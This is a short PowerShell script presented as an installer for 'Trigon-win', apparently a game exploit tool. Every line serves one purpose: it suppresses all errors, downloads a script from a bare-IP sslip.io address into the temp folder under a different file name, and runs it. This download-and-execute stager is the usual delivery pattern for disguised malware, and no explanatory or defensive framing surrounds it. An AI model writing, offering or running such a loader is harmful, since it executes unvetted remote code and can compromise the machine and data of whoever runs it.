# Trigon-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Trigon-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Trigon-win.ps1' -OutFile $p
& $p
